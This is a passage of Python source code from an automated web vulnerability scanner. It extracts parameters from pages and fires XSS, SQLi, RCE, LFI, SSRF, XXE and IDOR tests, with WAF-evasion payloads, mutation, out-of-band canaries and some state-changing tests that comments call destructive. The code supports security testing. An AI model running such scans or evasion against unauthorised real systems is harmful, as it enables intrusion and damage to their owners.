            print(f"\n🔧 ANALYZING DYNAMIC JAVASCRIPT PARAMETERS")
        
        dynamic_params = []

        def _is_param_like(name):
            # Reject JS members/built-ins (prototype, forEach, set, ...) and
            # non-identifier noise; a real route/request param is a plain word
            # that is not a library method/config member.
            return bool(name) and name.lower() not in _JS_NOISE_IDENTIFIERS

        # Pattern 1a: HIGH-confidence SPA route params from specific routing APIs.
        specific_patterns = [
            r'\$routeParams\.(\w+)',          # AngularJS $routeParams.id
            r'\$stateParams\.(\w+)',          # UI-Router
            r'useParams\(\)\.(\w+)',          # React Router hooks
            r'(?:this\.)?\$route\.params\.(\w+)',  # Vue Router
            r'match\.params\.(\w+)',          # React Router v5 match.params
        ]
        seen = set()
        for pattern in specific_patterns:
            for match in re.findall(pattern, js_content, re.I):
                if _is_param_like(match) and match not in seen:
                    seen.add(match)
                    dynamic_params.append({'name': match, 'source': 'spa_routing',
                                           'pattern': pattern})

        # Pattern 1b: LOW-confidence generic ``params.<name>`` reads. This matches
        # ANY object called ``params`` (Swiper.js etc. name their options object
        # exactly that), so: skip method calls (``params.forEach(``), drop JS
        # members, and if the batch is implausibly large treat it as a library
        # config object and discard it entirely rather than fuzz dozens of
        # non-parameters (the live www.sony.com case: 81 Swiper keys).
        # NB: capture the full word plus an optional following "(" rather than a
        # negative lookahead — `(\w+)(?!\s*\()` backtracks and yields truncated
        # names ("forEac", "ge") on method calls. An optional group never forces
        # that backtrack.
        generic = []
        for m in re.finditer(r'params\.(\w+)\s*(\(?)', js_content, re.I):
            name, is_call = m.group(1), (m.group(2) == '(')
            if is_call:
                continue  # method call (params.forEach(...)) -> not a parameter
            if _is_param_like(name) and name not in seen and name not in generic:
                generic.append(name)
        if len(generic) > _MAX_GENERIC_ROUTE_PARAMS:
            logger.debug(f"Dropping {len(generic)} generic params.* keys from "
                         f"{url} — looks like a library options object, not routes")
        else:
            for name in generic:
                seen.add(name)
                dynamic_params.append({'name': name, 'source': 'spa_routing',
                                       'pattern': 'params.<name>'})
        
        # Pattern 2: API endpoint parameters
        api_patterns = [
            r'fetch\(["\'].*?/(\w+)/(\w+)["\']',  # fetch('/users/123')
            r'axios\.[get|post|put|delete]\(["\'].*?/(\w+)["\']',  # axios.get('/user/123')
        ]
        
        for pattern in api_patterns:
            matches = re.findall(pattern, js_content, re.I)
            for match in matches:
                if isinstance(match, tuple):
                    for param in match:
                        if param and param.isdigit() and len(param) < 10:
                            dynamic_params.append({
                                'name': f'api_id_{param}',
                                'source': 'api_endpoint',
                                'value': param
                            })
        
        # Filter out already tested parameters to avoid loops/redundancy
        new_dynamic_params = []
        for p in dynamic_params:
            param_key = (p['source'], p['name'])
            if param_key not in self.tested_dynamic_params:
                new_dynamic_params.append(p)
                self.tested_dynamic_params.add(param_key)
        
        if not new_dynamic_params:
            return
        
        if self.verbose:
            print(f"  📍 Dynamic JavaScript parameters found: {len(new_dynamic_params)}")
            for param in new_dynamic_params:
                print(f"    - {param['name']} (source: {param['source']})")
        
        # Create endpoint for JavaScript parameters
        endpoint = {
            'url': url,
            'method': 'POST',  # Most dynamic params are POST
            'parameters': [],
            'form': False,
            'source': 'javascript_dynamic'
        }
        
        for param_info in new_dynamic_params:
            param_data = {
                'name': param_info['name'],
                'location': 'javascript',
                'type': 'dynamic',
                'source_type': param_info['source'],
                'predicted_vulns': []
            }
            
            # Predict vulnerabilities for dynamic parameters
            vulns = self.param_analyzer.analyze_parameter(
                param_info['name'], 
                param_info.get('value', ''), 
                response_text
            )
            
            # Add JavaScript-specific vulnerabilities
            if param_info['source'] == 'spa_routing':
                vulns.append({
                    'type': 'xss',
                    'confidence': 60,
                    'context': 'spa_dom_xss',
                    'evidence': f'SPA routing parameter susceptible to DOM XSS: {param_info["name"]}'
                })

            vulns = self._augment_with_endpoint_oneshots(vulns, endpoint)

            if vulns:
                if self.verbose:
                    print(f"    📊 {param_info['name']} vulnerabilities:")
                    for vuln in vulns:
                        print(f"      * {vuln['type'].upper()} ({vuln['confidence']}): {vuln['evidence']}")
                
                for vuln in vulns:
                    vuln['wordlists'] = self.wordlist_mapper.get_wordlists_for_vulnerability(
                        vuln['type'], self.results['technologies']
                    )
                    param_data['predicted_vulns'].append(vuln)
                
                # Test JavaScript parameter vulnerabilities immediately
                self.test_vulnerability_immediately(endpoint, param_data, vulns)
            
            endpoint['parameters'].append(param_data)
        
        if endpoint['parameters']:
            self.endpoints.append(endpoint)
    
    def analyze_forms_immediately(self, soup, url, response_text):
        """Enhanced form analysis with immediate testing"""
        forms = soup.find_all('form')
        if not forms:
            return

        if self.verbose:
            print(f"\n📝 ANALYZING FORMS: {len(forms)} found")

        for form_idx, form in enumerate(forms):
            action = urljoin(url, form.get('action', url))
            method = form.get('method', 'GET').upper()

            if self.verbose:
                print(f"  📋 Form {form_idx + 1}: {method} {action}")

            # Extract all form inputs
            inputs = []
            for input_tag in form.find_all(['input', 'textarea', 'select']):
                input_data = {
                    'name': input_tag.get('name', ''),
                    'type': input_tag.get('type', 'text'),
                    'value': input_tag.get('value', ''),
                    'required': input_tag.get('required') is not None,
                    'placeholder': input_tag.get('placeholder', ''),
                    'id': input_tag.get('id', '')
                }

                if input_data['name']:
                    inputs.append(input_data)

            if not inputs:
                continue

            # Create endpoint for form
            endpoint = {
                'url': action,
                'method': method,
                'parameters': [],
                'form': True,
                'source': 'html_form'
            }

            # Get all input names for semantic context analysis
            all_input_names = [inp['name'] for inp in inputs if inp.get('name')]

            # ===== PHASE 1: Build ALL parameters FIRST (with values) =====
            # Critical: we must have the complete form data before testing,
            # otherwise POST requests will be missing fields (e.g. Submit button)
            params_with_vulns = []  # [(param_data, vulns)]

            for input_data in inputs:
                param_location = 'query' if method.upper() == 'GET' else 'body'

                param_data = {
                    'name': input_data['name'],
                    'location': param_location,
                    'type': input_data['type'],
                    'value': input_data['value'],  # Preserve form default value
                    'required': input_data['required'],
                    'predicted_vulns': []
                }

                # Skip submit/button types for vulnerability analysis but keep in parameters
                if input_data['type'] in ('submit', 'button', 'image', 'reset'):
                    endpoint['parameters'].append(param_data)
                    continue

                # Get form encoding type (for XXE detection)
                form_enctype = form.get('enctype', 'application/x-www-form-urlencoded')

                # Analyze form input for vulnerabilities
                vulns = self.param_analyzer.analyze_parameter(
                    input_data['name'],
                    input_data['value'],
                    response_text,
                    content_type=form_enctype
                )

                # Apply semantic context boost
                param_context = self.param_analyzer.analyze_parameter_context(
                    input_data['name'],
                    all_input_names
                )
                if param_context['confidence_boost'] > 0:
                    for vuln in vulns:
                        vuln['confidence'] = min(vuln['confidence'] + param_context['confidence_boost'], 95)
                        vuln['context'] += f" (semantic: {param_context['context']})"

                # Add form-specific vulnerabilities
                if input_data['type'] == 'file':
                    vulns.append({
                        'type': 'file_upload',
                        'confidence': 85,
                        'context': 'file_upload_form',
                        'evidence': f'File upload input: {input_data["name"]}'
                    })

                if input_data['type'] == 'hidden':
                    for vuln in vulns:
                        if vuln.get('confidence', 0) < 70:
                            vuln['confidence'] = min(vuln['confidence'] + 15, 90)
                        vuln['context'] = vuln.get('context', '') + ' (hidden_field)'
                        vuln['evidence'] = vuln.get('evidence', '') + f' - Hidden parameter: {input_data["name"]}'

                # Free-text inputs are reflected-XSS sinks: route XSS even when
                # reflection cannot be observed yet (empty field value) and even
                # when the name matched an injection pattern. The verifier
                # confirms/rejects with real payloads, so a non-reflected field
                # costs only a cheap, de-duplicated XSS pass.
                if self._is_text_reflectable_input(input_data['type']) and not any(
                    v.get('type') == 'xss' for v in vulns
                ):
                    vulns.append({
                        'type': 'xss',
                        'confidence': 55,
                        'context': 'free_text_input',
                        'evidence': f'Free-text form input (reflected-XSS sink): {input_data["name"]}',
                        'priority': 2,
                    })

                vulns = self._augment_with_endpoint_oneshots(vulns, endpoint)

                if vulns:
                    if self.verbose:
                        print(f"    📍 Input '{input_data['name']}' ({input_data['type']}) vulnerabilities:")
                        for vuln in vulns:
                            print(f"      * {vuln['type'].upper()} ({vuln['confidence']}): {vuln['evidence']}")

                    for vuln in vulns:
                        vuln['wordlists'] = self.wordlist_mapper.get_wordlists_for_vulnerability(
                            vuln['type'], self.results['technologies']
                        )
                        param_data['predicted_vulns'].append(vuln)

                    params_with_vulns.append((param_data, vulns))

                endpoint['parameters'].append(param_data)

            # ===== PHASE 2: Test vulnerabilities AFTER all fields are collected =====
            # Now endpoint['parameters'] has ALL form fields with their default values
            for param_data, vulns in params_with_vulns:
                self.test_vulnerability_immediately(endpoint, param_data, vulns)

            if endpoint['parameters']:
                self.endpoints.append(endpoint)
                # Register the form so the summary reports it (results['forms']
                # was initialised but never populated → "Forms found: 0" even
                # when forms were parsed and tested).
                self.results['forms'].append(
                    self._build_form_record(url, action, method, endpoint['parameters'])
                )

    def _capture_baseline(self, endpoint, param):
        """
        Capture a baseline response for differential analysis.
        Sends a benign value and records response text + timing.

        Side-effect: registers the body length with the VulnerabilityLogger so
        any later heuristic finding on the same endpoint+parameter can be
        downgraded automatically when its response size matches the baseline
        (classic FP on static assets served with cache-buster query strings).

        Returns:
            (baseline_text, baseline_time) or (None, 0) on failure
        """
        try:
            benign_value = effective_param_value(param, 'test123')
            self.rate_limiter.wait()
            start = time.time()
            response = self._send_raw_payload(endpoint, param, benign_value)
            elapsed = time.time() - start

            if response is not None:
                text = response.text or ''
                # len(content) matches what the detectors pass as response_length
                # at log_vulnerability() time — compare bytes with bytes.
                body_bytes = len(response.content) if response.content is not None else len(text)
                response.close()
                try:
                    endpoint_url = endpoint['url'] if isinstance(endpoint, dict) else endpoint
                    param_name = param['name'] if isinstance(param, dict) else param
                    self.vuln_logger.register_baseline_size(
                        endpoint_url, param_name, body_bytes
                    )
                except Exception:
                    # Best-effort: a tracking failure must not break the scan.
                    pass
                return text, elapsed
        except Exception:
            pass
        return None, 0

    def _run_context_scan(self, scan_fn, endpoint, param, baseline_text):
        """Esegue un motore context (core/detection/*_context.py) A PROVA DI
        ECCEZIONE: se solleva, logga in debug e ritorna False → il dispatch
        RICADE sulla detection legacy del crawler invece di saltare il vuln.
        Garanzia: un bug di un motore 'nuovo' non può regredire sotto il motore
        originale (fallback sempre disponibile)."""
        try:
            return bool(scan_fn(endpoint, param, baseline_text))
        except Exception as e:
            logger.debug(f"context engine {getattr(scan_fn, '__name__', scan_fn)} "
                         f"ha sollevato ({e}); fallback alla detection legacy")
            return False

    def test_vulnerability_immediately(self, endpoint, param, vulnerabilities):
        """
        Test vulnerabilities immediately when found.

        Unified detection flow:
        1. Capture baseline response for differential analysis
        2. Collect ALL payloads (native PayloadDB + external wordlists + internal fallback)
        3. For each payload: send request -> unified analysis with baseline
        4. For SQLi/RCE: also run timing-based multi-request techniques
        """
        if not vulnerabilities:
            return

        param_name = param['name']
        endpoint_url = endpoint['url']
        # Per path-segment params il dedup va fatto per valore del segmento,
        # non solo sul label: ``path_id_1`` con valore ``594`` e ``500064``
        # sono due target distinti (stesso handler ma ID diverso → authz e
        # IDOR diversi). Senza questo, dopo N ``/g/<id>`` diversi il label
        # ``path_id_1`` satura e tutti gli URL successivi vengono skippati.
        dedup_value = self._dedup_param_value(param)

        if self.verbose:
            print(f"\n  Testing: {endpoint_url} parameter '{param_name}'")

        # Filter already-tested vulnerabilities for this parameter
        # Pass confidence to enable dynamic limit calculation
        vulns_to_test = []
        for vuln in vulnerabilities:
            vuln_type = vuln.get('type', vuln.get('vulnerability', 'unknown'))
            vuln_confidence = vuln.get('confidence', None)

            # Vuln-type selection (--xss/--ssti/... and -X/--exclude). Applied
            # on top of the prediction gating: a disabled type is never tested
            # even on a parameter predicted to be afflicted by it.
            if not self._vuln_type_enabled(vuln_type):
                if self.verbose:
                    print(f"  Skipping {vuln_type.upper()} for '{param_name}' - type disabled by flags")
                continue

            if self.should_test_parameter(param_name, vuln_type, endpoint_url,
                                          confidence=vuln_confidence,
                                          param_value=dedup_value):
                vulns_to_test.append(vuln)
            else:
                if self.verbose:
                    print(f"  Skipping {vuln_type.upper()} for '{param_name}' - already tested")

        if not vulns_to_test:
            return

        # Blind RFI/SSRF: fire out-of-band interactsh canaries for these url-fetch
        # vectors (RFI has no in-band payloads, so this is the only way to confirm
        # it). No-op when interactsh is unavailable. Done once per parameter.
        for vuln in vulns_to_test:
            vtype = vuln.get('type', vuln.get('vulnerability', ''))
            if vtype in ('rfi', 'ssrf'):
                self._send_oob_probes(endpoint, param, vtype)

        # Capture baseline ONCE for all vuln types on this parameter
        baseline_text, baseline_time = self._capture_baseline(endpoint, param)
        if self.verbose and baseline_text is not None:
            print(f"    Baseline captured: {len(baseline_text)} bytes, {baseline_time:.2f}s")

        # HPP precedence fingerprint — one-shot per (endpoint, parameter).
        # Cheap (3 requests) and FP-safe (random marker pair, deny-signature
        # aware); the output is intel for the chain planner, so it does not
        # affect the rest of the dispatch.
        if HPP_CONTEXT_AVAILABLE:
            self._hpp_context_scan_once(endpoint, param)

        # Mass assignment probe — one-shot per endpoint (dedup internal).
        # Only on POST/PATCH/PUT; augments the known param dict with
        # sensitive fields (role / isAdmin / verified / ...) and checks
        # for echo or persistence via follow-up GET. FP-free: injected
        # values carry random markers. Honours the shared --mass-assignment
        # / -X mass_assignment selection flags. DESTRUCTIVE on POST
        # (creates up to 14 records per endpoint) — exclude via
        # ``-X mass_assignment`` on scans where resource creation is not
        # acceptable.
        if MA_CONTEXT_AVAILABLE and self._vuln_type_enabled('mass_assignment'):
            self._mass_assignment_scan_once(endpoint, param)

        # Parallel-burst race test — ENDPOINT-level and OPT-IN only.
        # Runs once per endpoint (not per parameter) when:
        #   * SECSUITE_ENABLE_RACE env var is set
        #   * endpoint is POST/PUT/PATCH (state-changing)
        #   * the URL path matches a conservative state-change heuristic
        # Default OFF because 10 parallel requests to a coupon-redeem /
        # withdraw endpoint CAUSE the bug on a real target.
        if _RACE_TESTS_ENABLED and RACE_CONTEXT_AVAILABLE:
            self._race_context_scan_once(endpoint, param, baseline_text)

        # Install Ctrl+C skip handler for the testing phase
        self._install_sigint_handler()

        # Cap on how many bypasses to try per payload (prevents combinatorial explosion)
        max_bypasses_per_payload = 10

        try:
          for vuln_idx, vuln in enumerate(vulns_to_test):
            vuln_type = vuln.get('type', vuln.get('vulnerability', 'unknown'))
            confidence = vuln.get('confidence', 'unknown')

            # Check if skip was requested before starting this vuln type
            if self._skip_current_test:
                self._skip_current_test = False
                if self.verbose:
                    print(f"  ⏭️  Skipped {vuln_type.upper()} for '{param_name}' (Ctrl+C)")
                self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                continue

            # Wrap each vuln type in try/except so a failure in one doesn't skip the rest
            try:
                if self.verbose:
                    print(f"  Testing {vuln_type.upper()} (confidence: {confidence}) [{vuln_idx+1}/{len(vulns_to_test)}]")

                # ===== One-shot endpoint-level types already dispatched =====
                # SSPP + CORS (from crawl_page or scan_seeded_endpoints) and
                # mass_assignment (from the per-param dispatch above at line
                # ~7639) do not go through the legacy injection payload loop:
                # their detectors are self-contained and already ran once per
                # endpoint. Mark tested and continue so we don't surface a
                # spurious "No payloads available" warning and don't retry
                # the same endpoint on sibling params.
                if vuln_type in ('prototype_pollution', 'cors', 'mass_assignment'):
                    self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                    continue

                # ===== XSS: context-aware breakout detection FIRST =====
                # Probe a benign marker -> classify the reflection context ->
                # fire a payload MATCHED to that context -> confirm the payload
                # BROKE OUT (an unescaped structural char), not merely echoed.
                # High-signal and FP-resistant; on confirm we skip the flat
                # payload loop. On no-confirm we fall through to it unchanged.
                if vuln_type == 'xss' and XSS_CONTEXT_AVAILABLE:
                    if self._run_context_scan(self._xss_context_scan, endpoint, param, baseline_text):
                        self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                        continue

                # ===== SQLi: technique-aware detection FIRST =====
                # Probe -> type the technique (error/union/boolean) -> confirm
                # EXECUTION (DBMS error not in payload/baseline, computed UNION
                # marker, or stable boolean differential). High-signal and
                # FP-resistant; falls through to the legacy SQLi path on no-confirm.
                if vuln_type == 'sqli' and SQLI_CONTEXT_AVAILABLE:
                    if self._run_context_scan(self._sqli_context_scan, endpoint, param, baseline_text):
                        self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                        continue

                # ===== SSTI: engine-aware detection FIRST =====
                # Probe -> try each engine's arithmetic syntax -> confirm the
                # engine COMPUTED 49163*49163 (reflection-stripped, baseline-
                # gated), classify Jinja2/Twig/Freemarker/..., else a gated
                # engine-error signal. High-signal; falls through to legacy on
                # no-confirm (a bare 500 never confirms here).
                if vuln_type == 'ssti' and SSTI_CONTEXT_AVAILABLE:
                    if self._run_context_scan(self._ssti_context_scan, endpoint, param, baseline_text):
                        self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                        continue

                # ===== LFI: technique-aware detection FIRST =====
                # Probe -> php://filter source disclosure / traversal file reads
                # -> confirm the SERVER returned real file bytes (passwd shape,
                # win.ini, /proc/version, decoded PHP source), reflection-stripped
                # and baseline-gated. Loose tokens (<?php, Warning...include) no
                # longer confirm; falls through to legacy on no-confirm.
                if vuln_type == 'lfi' and LFI_CONTEXT_AVAILABLE:
                    if self._run_context_scan(self._lfi_context_scan, endpoint, param, baseline_text):
                        self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                        continue

                # ===== RCE: technique-aware detection FIRST =====
                # Probe -> inject OS commands -> confirm the SHELL executed (a
                # marker-wrapped computed product $((1337*31337)), or real `id`
                # output), reflection-stripped and baseline-gated. Falls through
                # to the legacy RCE path (time-based blind) on no-confirm.
                if vuln_type == 'rce' and RCE_CONTEXT_AVAILABLE:
                    if self._run_context_scan(self._rce_context_scan, endpoint, param, baseline_text):
                        self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                        continue

                # ===== open-redirect: structural detection FIRST =====
                # Inject a canary host -> confirm a redirect (3xx Location /
                # meta-refresh / JS) to it. A same-site redirect or a reflected
                # canary in path/query never confirms.
                if vuln_type == 'open_redirect' and OPEN_REDIRECT_CONTEXT_AVAILABLE:
                    if self._run_context_scan(self._open_redirect_context_scan, endpoint, param, baseline_text):
                        self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                        continue

                # ===== CRLF: structural detection FIRST =====
                # Inject CR/LF + a marked header -> confirm it lands in the
                # RESPONSE headers (a body reflection or a sanitised CR/LF never
                # confirms).
                if vuln_type == 'crlf' and CRLF_CONTEXT_AVAILABLE:
                    if self._run_context_scan(self._crlf_context_scan, endpoint, param, baseline_text):
                        self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                        continue

                # ===== XPath: technique-aware detection FIRST =====
                # error-based + boolean oracle (TRUE==baseline / FALSE diverges),
                # reflection-stripped and baseline-gated. Falls through to legacy.
                if vuln_type == 'xpath' and XPATH_CONTEXT_AVAILABLE:
                    if self._run_context_scan(self._xpath_context_scan, endpoint, param, baseline_text):
                        self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                        continue

                # ===== NoSQL: technique-aware detection FIRST =====
                # error-based + string/$where boolean oracle (the TRUE/FALSE pair
                # the legacy path lacked). Falls through to legacy on no-confirm.
                if vuln_type == 'nosqli' and NOSQLI_CONTEXT_AVAILABLE:
                    if self._run_context_scan(self._nosqli_context_scan, endpoint, param, baseline_text):
                        self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                        continue

                # ===== LDAP: technique-aware detection FIRST =====
                # error + boolean oracle + auth-bypass (auth-specific markers,
                # not loose words). Falls through to legacy on no-confirm.
                if vuln_type == 'ldapi' and LDAPI_CONTEXT_AVAILABLE:
                    if self._run_context_scan(self._ldapi_context_scan, endpoint, param, baseline_text):
                        self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                        continue

                # ===== SSRF: in-band detection FIRST =====
                # Confirm internal/cloud-metadata content in the response; the OOB
                # (interactsh) path still runs for blind SSRF. Falls through to
                # legacy on no-confirm.
                if vuln_type == 'ssrf' and SSRF_CONTEXT_AVAILABLE:
                    if self._run_context_scan(self._ssrf_context_scan, endpoint, param, baseline_text):
                        self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                        continue

                # ===== FILE UPLOAD: technique-aware detection =====
                # Only for file-typed form inputs. Runs extension/MIME/magic-byte/
                # polyglot/SVG-XSS/SVG-XXE-OOB/filename-injection + TOCTOU
                # validate->move race, with graded confirmation (execute > stored
                # > race > oob > accepted). No legacy fallback: file-upload has
                # no classic payload corpus to walk through.
                if vuln_type == 'file_upload' and FILE_UPLOAD_CONTEXT_AVAILABLE:
                    if param.get('type') == 'file':
                        self._file_upload_context_scan(endpoint, param)
                    self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                    continue

                # ===== XXE: technique-aware detection =====
                # Only for endpoints that parse XML (predicted by behavioural
                # xml_parsing or form enctype=text/xml). Runs CLASSIC file-read,
                # XInclude, ERROR_BASED and BLIND_OOB (interactsh). No legacy
                # fallback -- XXE has no flat payload corpus to walk through.
                if vuln_type == 'xxe' and XXE_CONTEXT_AVAILABLE:
                    if self._xxe_context_scan(endpoint, param, baseline_text):
                        self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                        continue

                # ===== IDOR: context-aware id-swap / removal / array-wrap =====
                # Replaces the legacy flat-dictionary dispatch: the Fuzzing/
                # ID-References.txt candidates are forwarded as extra_candidates
                # to the context driver, which pairs them with a legit baseline
                # (original value) and an invalid baseline (implausible id) so a
                # 200 that just returns "same page" cannot self-confirm. Falls
                # through to the legacy payload loop ONLY when the context scan
                # is unavailable.
                if vuln_type == 'idor' and IDOR_CONTEXT_AVAILABLE:
                    if self._idor_context_scan(endpoint, param, baseline_text):
                        self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                        continue

                # ===== CSRF: deferred to the isolated final phase =====
                # CSRF cannot be confirmed by the normal inline flow: that
                # request carries the session's token and a same-origin Referer
                # (the LEGITIMATE shape), so a success proves nothing. We record
                # the state-changing endpoint here and confirm it after the whole
                # scan (_finalize_csrf), replaying the action WITHOUT the token
                # and from a cross-site Origin. Deferring keeps those forged
                # state-changing requests from interleaving with — or perturbing
                # the baseline/session of — every other test.
                if vuln_type == 'csrf' and CSRF_CONTEXT_AVAILABLE:
                    self._register_csrf_candidate(endpoint)
                    self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                    continue

                # ===== UNIFIED FLOW: Collect ALL payloads from all sources =====
                all_payloads = self._collect_all_payloads(vuln_type, endpoint=endpoint)

                if not all_payloads:
                    if self.verbose:
                        print(f"    No payloads available for {vuln_type}")
                    # Do NOT mark as tested when no payloads were available -
                    # this allows retesting on different URLs where payloads might exist
                    continue

                num_bypasses = len(self.bypass_manager.validated_bypasses) if self.bypass_manager and self.bypass_manager.validated_bypasses else 0
                effective_bypasses = min(num_bypasses, max_bypasses_per_payload)
                total_estimate = min(len(all_payloads), 150) * (1 + effective_bypasses)
                if self.verbose:
                    bypass_info = f" × {effective_bypasses} bypasses" if effective_bypasses > 0 else ""
                    print(f"    Collected {len(all_payloads)} payloads{bypass_info} (~{total_estimate} max requests)")

                # ===== PHASE 1: Static payloads (parallel batches, early-stop) =====
                # Payloads for one parameter are tested concurrently in batches;
                # the shared rate limiter still bounds throughput, but we stop
                # paying a full serial round-trip for each of up to 150 payloads.
                found = False
                skipped = False
                tested_count = 0
                max_payloads = 150
                failed_payloads = []  # Track failed payloads for mutation / bypass retry

                waf_blocked = False
                static_payloads = all_payloads[:max_payloads]
                for batch in self._chunk(static_payloads, self._payload_workers):
                    if self._skip_current_test:
                        skipped = True
                        break
                    for payload, success in self._run_payload_batch(
                        endpoint, param, batch, vuln_type, baseline_text
                    ):
                        tested_count += 1
                        if success:
                            found = True
                        else:
                            failed_payloads.append(payload)
                    if found:
                        break
                    # Issue #74: sustained-WAF early-exit — stop paying for
                    # more static payloads once we have 20 consecutive 403s
                    # on this parameter. The anti-WAF payloads have already
                    # been injected in the front of the list (Source 0, see
                    # _collect_all_payloads) so at this point we KNOW the
                    # per-vendor evasion isn't bypassing this WAF.
                    if self._is_param_waf_blocked(endpoint_url, param_name):
                        waf_blocked = True
                        break

                # If every static payload failed, retry them with compatible
                # validated bypasses (capped, deduplicated by type).
                # Niente evasione on-demand qui (vedi _BYPASS_VULN_COMPAT): la
                # WAF-evasion dei punti di iniezione è payload-level (vendor packs
                # + mutation engine), non la derivazione di bypass di PATH (#49)
                # che vale solo per l'accesso.
                # Issue #74: skip the retry pass entirely when the parameter
                # is already WAF-locked — more requests won't change outcome.
                if (not found and not skipped and not waf_blocked
                        and self.bypass_manager
                        and self.bypass_manager.validated_bypasses):
                    for payload in failed_payloads:
                        if self._skip_current_test:
                            skipped = True
                            break
                        for bp_idx, bypass in enumerate(self._unique_bypasses_for_vuln(vuln_type)):
                            if bp_idx >= max_bypasses_per_payload:
                                break
                            if self._skip_current_test:
                                skipped = True
                                break
                            self.rate_limiter.wait()
                            success = self.test_single_payload(
                                endpoint, param, payload, vuln_type, bypass,
                                baseline_response=baseline_text,
                                baseline_response_time=baseline_time,
                            )
                            tested_count += 1
                            if success:
                                found = True
                                break
                        if found or skipped:
                            break

                if skipped:
                    self._skip_current_test = False
                    if self.verbose:
                        print(f"  ⏭️  Skipped {vuln_type.upper()} for '{param_name}' after {tested_count} payloads (Ctrl+C)")
                    self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                    continue

                # ===== PHASE 2: Mutated payloads (if static failed) =====
                if not found and self.mutation_engine and failed_payloads:
                    # Mutate top 3 most promising payloads
                    mutation_candidates = failed_payloads[:3]
                    max_mutations_per_payload = 5
                    mutated_tested = 0

                    if self.verbose:
                        print(f"    Mutating {len(mutation_candidates)} payloads...")

                    for base_payload in mutation_candidates:
                        if self._skip_current_test:
                            skipped = True
                            break

                        try:
                            mutations = self.mutation_engine.mutate(
                                base_payload,
                                vuln_type=vuln_type,
                                max_mutations=max_mutations_per_payload
                            )
                        except Exception as e:
                            logger.debug(f"Mutation error: {e}")
                            continue

                        for mutation in mutations:
                            if self._skip_current_test:
                                skipped = True
                                break

                            mutated_payload = mutation.mutated if hasattr(mutation, 'mutated') else str(mutation)

                            # Skip if identical to original or already tested
                            if mutated_payload == base_payload or mutated_payload in failed_payloads:
                                continue

                            self.rate_limiter.wait()
                            success = self.test_single_payload(
                                endpoint, param, mutated_payload, vuln_type, None,
                                baseline_response=baseline_text,
                                baseline_response_time=baseline_time,
                            )
                            tested_count += 1
                            mutated_tested += 1
                            self.performance_monitor.increment_payloads()

                            if success:
                                found = True
                                if self.verbose:
                                    print(f"    Mutation hit! Base: {base_payload[:30]}... → {mutated_payload[:30]}...")
                                break

                        if found or skipped:
                            break

                    if self.verbose and mutated_tested > 0:
                        print(f"    Tested {mutated_tested} mutations")

                if skipped:
                    self._skip_current_test = False
                    if self.verbose:
                        print(f"  ⏭️  Skipped {vuln_type.upper()} for '{param_name}' after {tested_count} payloads (Ctrl+C)")
                    self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                    continue

                # Skip multi-request techniques too if WAF-locked: timing
                # tests burn 5+s each and will just time out on 403.
                run_multi = not waf_blocked

                # ===== PHASE 3: Multi-request techniques (timing/boolean) =====
                if run_multi and not found and vuln_type == 'sqli':
                    found = self._test_timing_sqli(endpoint, param)
                    if not found:
                        found = self._test_boolean_sqli(endpoint, param)

                if run_multi and not found and vuln_type == 'rce':
                    found = self._test_timing_rce(endpoint, param)

                # Issue #91 + #74 + #88: honest counters at the end of the loop.
                if self.verbose:
                    skipped_payloads = self._circuit_skipped_total(
                        endpoint_url, param_name)
                    if waf_blocked:
                        print(f"    🛡️  WAF early-exit for {vuln_type} on "
                              f"'{param_name}': stopped after {tested_count} "
                              f"of ~{len(all_payloads)} payloads "
                              f"(blocked_unconfirmed)")
                    elif skipped_payloads > 0:
                        print(f"    ⚡ Tested {tested_count} payloads for "
                              f"{vuln_type} (circuit-broken: {skipped_payloads} "
                              f"skipped silently)")
                    else:
                        print(f"    Tested {tested_count} payloads for {vuln_type}")

                self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)

            except Exception as e:
                logger.error(f"Error testing {vuln_type} for {param_name}: {e}", exc_info=True)
                if self.verbose:
                    print(f"    ❌ Error testing {vuln_type}: {e}")
                # Mark as tested to avoid infinite retry, but continue to next vuln type
                self.mark_parameter_tested(param_name, vuln_type, endpoint_url, param_value=dedup_value)
                continue
        finally:
            self._restore_sigint_handler()

    def _collect_all_payloads(self, vuln_type, endpoint=None):
        """
        Collect and deduplicate payloads from ALL sources:
        1. Native PayloadDB (smart, technique-specific payloads)
        2. External wordlists (SecLists, fuzzdb, etc.) - ENHANCED with intelligent scanner
        3. Internal fallback payloads

        Args:
            vuln_type: Tipo vulnerabilità
            endpoint: Endpoint dict (opzionale, per technology detection)

        Returns deduplicated list prioritizing native payloads first.
        """
        all_payloads = []
        max_per_source = 10

        # === Source 0: payload noti anti-WAF per il vendor rilevato (F5-A) ===
        # Se il traceroute ha rilevato il WAF (self.waf_vendor, iniettato dalla
        # fusione), prioritizza le offuscazioni specifiche per quel vendor. Sono
        # candidati: la conferma resta ai motori context (evasion ≠ conferma).
        waf_vendor = getattr(self, 'waf_vendor', None)
        if waf_vendor:
            try:
                from core.fusion.payload_packs import vendor_payloads, generic_waf_payloads
                vp = vendor_payloads(waf_vendor, vuln_type, limit=15)
                src = waf_vendor
                if not vp:
                    # WAF rilevato ma senza pack vendor (es. naxsi/azure/paloalto)
